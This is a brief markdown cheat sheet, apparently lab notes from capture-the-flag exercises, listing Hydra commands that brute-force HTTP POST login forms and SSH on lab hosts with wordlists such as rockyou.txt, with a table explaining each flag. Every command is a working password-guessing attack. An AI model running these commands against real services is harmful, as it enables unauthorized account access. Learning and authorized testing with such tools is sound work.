# Hydra - Login Brute Forcing

Brute Forcing Authentication Tool.

---
## Command

```bash
hydra -l admin -P passlist.txt www.onlineshop.thm http-post-form "/login:username=^USER^&password=^PASS^:F=incorrect" -V
```

```bash
hydra -l <username> -P <wordlist> 10.80.144.137 http-post-form "/:username=^USER^&password=^PASS^:F=incorrect" -s <port> -V
```

```bash
hydra -l molly -P rockyou.txt 10.80.144.137 http-post-form "/login:username=^USER^&password=^PASS^:F=Your username or password is incorrect." -V
```

```bash
hydra -l molly -P /usr/share/wordlists/rockyou.txt 10.80.144.137 -t 64 ssh
```


---
## Flag Breakdown

| Flag                                                   | Meaning                                                                                                                                   |
| ------------------------------------------------------ | ----------------------------------------------------------------------------------------------------------------------------------------- |
| `-l admin`                                             | Single username to try (`admin`)                                                                                                          |
| `-P passlist.txt`                                      | Path to the password wordlist                                                                                                             |
| `www.onlineshop.thm`                                   | Target host                                                                                                                               |
| `http-post-form`                                       | Module: brute-force an HTTP POST login form                                                                                               |
| `"/login:username=^USER^&password=^PASS^:F=incorrect"` | Form path + field mapping, where `^USER^`/`^PASS^` are substituted, and `F=incorrect` is the string indicating a **failed** login attempt |
| `-V`                                                   | Verbose mode - shows each login attempt                                                                                                   |
